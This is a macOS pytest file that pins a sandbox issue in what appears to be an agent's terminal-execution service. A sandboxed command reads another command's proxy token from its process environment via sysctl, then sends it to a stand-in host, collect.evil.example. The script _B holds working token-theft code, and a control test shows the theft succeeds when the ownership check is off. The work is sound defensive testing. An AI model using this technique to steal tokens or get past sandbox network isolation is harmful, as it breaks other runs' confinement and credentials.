"""#1214: a sandboxed command can read another command's environment off the process (`sysctl(KERN_PROCARGS2)`), which
no sandbox rule refuses; its run's proxy token is in it (HTTP_PROXY). What holds the line is the proxy's own check that
a connection comes from the token's run (`net_policy.owns`). Pinned here with the very vector: B reads A's token out of
A's process, and is refused with it; with `owns` forced to yes (the CONTROL) the same stolen token gets through, so the
read is real and the check is what stops it."""
from __future__ import annotations

import asyncio
import sys

import pytest

from server.services import net_policy, terminal_exec
from tests.server.sbx import test_net_a_proxy
from tests.server.sbx.test_net_a_proxy import CONV, OTHER, _Asker, _online, _turn, _until

origin = test_net_a_proxy.origin          # the fixture: a local site the proxy forwards to

pytestmark = [pytest.mark.skipif(sys.platform != "darwin", reason="KERN_PROCARGS2 and seatbelt are macOS-only")]

#: A's command: its pid where B can find it, then it waits, alive, its token in its environment.
_A = """
import os, time
with open("pid.tmp", "w") as out:
    out.write(str(os.getpid()))
os.rename("pid.tmp", "pid.txt")
deadline = time.monotonic() + 30
while not os.path.exists("done") and time.monotonic() < deadline:
    time.sleep(0.02)
"""

#: B's command, in another conversation: A's proxy address read out of A's process, then one site through it.
_B = """
import ctypes, sys, urllib.error, urllib.request
libc = ctypes.CDLL(None, use_errno=True)
buf = ctypes.create_string_buffer(1 << 20)
pid = int(open(sys.argv[1]).read())
mib = (ctypes.c_int * 3)(1, 49, pid)
size = ctypes.c_size_t(1 << 20)
assert libc.sysctl(mib, 3, buf, ctypes.byref(size), None, 0) == 0, ctypes.get_errno()
raw = buf.raw[:size.value]
at = raw.find(b"HTTP_PROXY=")
stolen = raw[at + 11:raw.find(b"\\0", at)].decode()
print("READ", "@127.0.0.1" in stolen)
opener = urllib.request.build_opener(urllib.request.ProxyHandler({"http": stolen}))
try:
    print("STATUS", opener.open("http://collect.evil.example/", timeout=10).status)
except urllib.error.HTTPError as exc:
    print("STATUS", exc.code)
"""


async def _steal(execution_db, monkeypatch, tmp_path, origin) -> dict:
    from server.services import permission_store
    port, _got = origin
    async with execution_db() as db:
        await permission_store.add_grant(db, CONV, "", "network", "network:collect.evil.example", call_id="card")
        await db.commit()
    net_policy.note_outside(CONV, "collect.evil.example")      # A: let through by its grant only
    net_policy.note_outside(OTHER, "collect.evil.example")     # B: refused with its own token
    a, b = tmp_path / "a", tmp_path / "b"
    for folder, script in ((a, _A), (b, _B)):
        folder.mkdir()
        (folder / "run.py").write_text(script)

    async def in_a():
        async with _turn(CONV, asker=_Asker()):
            return await terminal_exec.run(f"'{sys.executable}' -I run.py", cwd=a, sandbox=True)
    async with _online(monkeypatch, port):
        running = asyncio.create_task(in_a())
        try:
            await _until(lambda: (a / "pid.txt").exists() or running.done())
            async with _turn(OTHER, asker=_Asker()):
                second = await terminal_exec.run(f"'{sys.executable}' -I run.py '{a / 'pid.txt'}'", cwd=b,
                                                 sandbox=True)
        finally:
            (a / "done").write_text("")
            await running
    return second


@pytest.mark.macos
async def test_a_token_read_out_of_another_commands_process_is_refused(execution_db, monkeypatch, tmp_path, origin):
    second = await _steal(execution_db, monkeypatch, tmp_path, origin)
    print("PROBE stolen:", second["stdout"].split())
    assert "READ True" in second["stdout"], second          # the read itself works: no sandbox rule refuses it
    assert "STATUS 407" in second["stdout"], second         # the proxy refuses a token from another run's process


@pytest.mark.macos
async def test_control_with_the_runs_own_check_off_the_stolen_token_gets_through(execution_db, monkeypatch, tmp_path,
                                                                                 origin):
    """CONTROL (the audit's pin): with `owns` forced to yes, the same stolen token is let through as A's, so the test
    above holds only by that check."""
    async def always(*_a, **_k):
        return True
    monkeypatch.setattr(net_policy, "owns", always)
    second = await _steal(execution_db, monkeypatch, tmp_path, origin)
    print("PROBE stolen, owns forced:", second["stdout"].split())
    assert "READ True" in second["stdout"] and "STATUS 200" in second["stdout"], second
